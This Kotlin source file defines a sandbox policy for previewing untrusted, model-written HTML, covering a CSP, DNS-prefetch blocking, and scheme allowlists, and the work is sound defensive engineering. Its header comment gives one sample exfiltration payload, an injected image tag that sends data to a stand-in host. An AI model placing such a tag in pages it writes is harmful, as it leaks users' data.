// Signed: Kev + claude-fable-5.2, 2026-12-16. Prior: none (new file; the Mac's ArtifactSandboxPolicy.swift,
// signed there by claude-opus-4-8 and Kev + claude-opus-5-5, is the model this ports).
// Context: a page the model wrote opens in a WebView with JavaScript on and nothing blocking sub-resources, so an
// injected `<img src=https://x/?d=...>` could send data out. Every decision about what a page may load or follow
// lives here, pure, so a typo fails a test instead of quietly un-sealing the preview.
// Confidence: 0.85 (pure and pinned; that the WebView obeys it is for the instrumented canary, not yet run).
package app.m1k3.ai.domain.chat.artifact

/**
 * The hermetic seal for the page preview. A page is UNTRUSTED, model-written HTML. Three layers, each decided here:
 *
 *  1. The view turns JavaScript off and blocks network loads (the view's job; pinned by a source scan).
 *  2. [allowsRequest] answers every sub-resource request: only the inert `about:` and `data:` schemes pass.
 *  3. [CONTENT_SECURITY_POLICY] and [sealHead] lead every document, closing what a request filter misses.
 *
 * [allowsNavigation] is the top-level allowlist: a tapped link goes nowhere but within the page.
 */
object ArtifactSandboxPolicy {
    /**
     * The Mac's CSP, word for word. `connect-src 'none'` is the directive that stops fetch, XHR, WebSocket and
     * EventSource; data: images, data: fonts and inline styles are allowed so a static page still draws.
     */
    const val CONTENT_SECURITY_POLICY =
        "default-src 'none'; img-src data:; style-src 'unsafe-inline'; font-src data:; connect-src 'none'"

    /** The CSP as a `<meta>` element. */
    val cspMetaTag: String =
        "<meta http-equiv=\"Content-Security-Policy\" content=\"$CONTENT_SECURITY_POLICY\">"

    /**
     * DNS prefetch off: a lookup is the one egress no CSP directive governs (a name the page chose can carry
     * data). The Mac's root capture showed none made even without this; it stays as cheap insurance.
     */
    val dnsPrefetchOffMetaTag: String = "<meta http-equiv=\"x-dns-prefetch-control\" content=\"off\">"

    /** What leads every document, before any byte the page wrote: the CSP, then DNS prefetch off. */
    val sealHead: String = cspMetaTag + "\n" + dnsPrefetchOffMetaTag

    /** Whether a sub-resource request (image, stylesheet, font, frame, fetch...) may be answered: only `about:` and `data:`. */
    fun allowsRequest(url: String): Boolean {
        val scheme = schemeOf(normalised(url))
        return scheme == "about" || scheme == "data"
    }

    /**
     * Whether a top-level navigation (a tapped link, a meta refresh, a script redirect) may go ahead: only
     * `about:` or no scheme at all (an in-page anchor). Not `data:`: a followed data: link is a fresh document
     * with none of our CSP. A protocol-relative address (`//host`, or with backslashes) has no scheme but names a host.
     */
    fun allowsNavigation(url: String): Boolean {
        val clean = normalised(url)
        return when (schemeOf(clean)) {
            "about" -> true
            null -> !clean.replace('\\', '/').startsWith("//")
            else -> false
        }
    }

    /** What a browser reads before the scheme: leading blanks and control characters go, and so does any tab or line break inside. */
    private fun normalised(url: String): String =
        url.filterNot { it == '\t' || it == '\n' || it == '\r' }.trimStart { it <= ' ' }

    /** The lower-cased scheme of [clean] (RFC 3986: a letter, then letters, digits, `+`, `-`, `.`, then a colon), or null when there is none. */
    private fun schemeOf(clean: String): String? {
        val colon = clean.indexOf(':')
        if (colon <= 0) return null
        val candidate = clean.substring(0, colon)
        val valid = candidate[0].isAsciiLetter() && candidate.all { it.isAsciiLetter() || it in '0'..'9' || it == '+' || it == '-' || it == '.' }
        return if (valid) candidate.lowercase() else null
    }

    private fun Char.isAsciiLetter() = this in 'a'..'z' || this in 'A'..'Z'
}
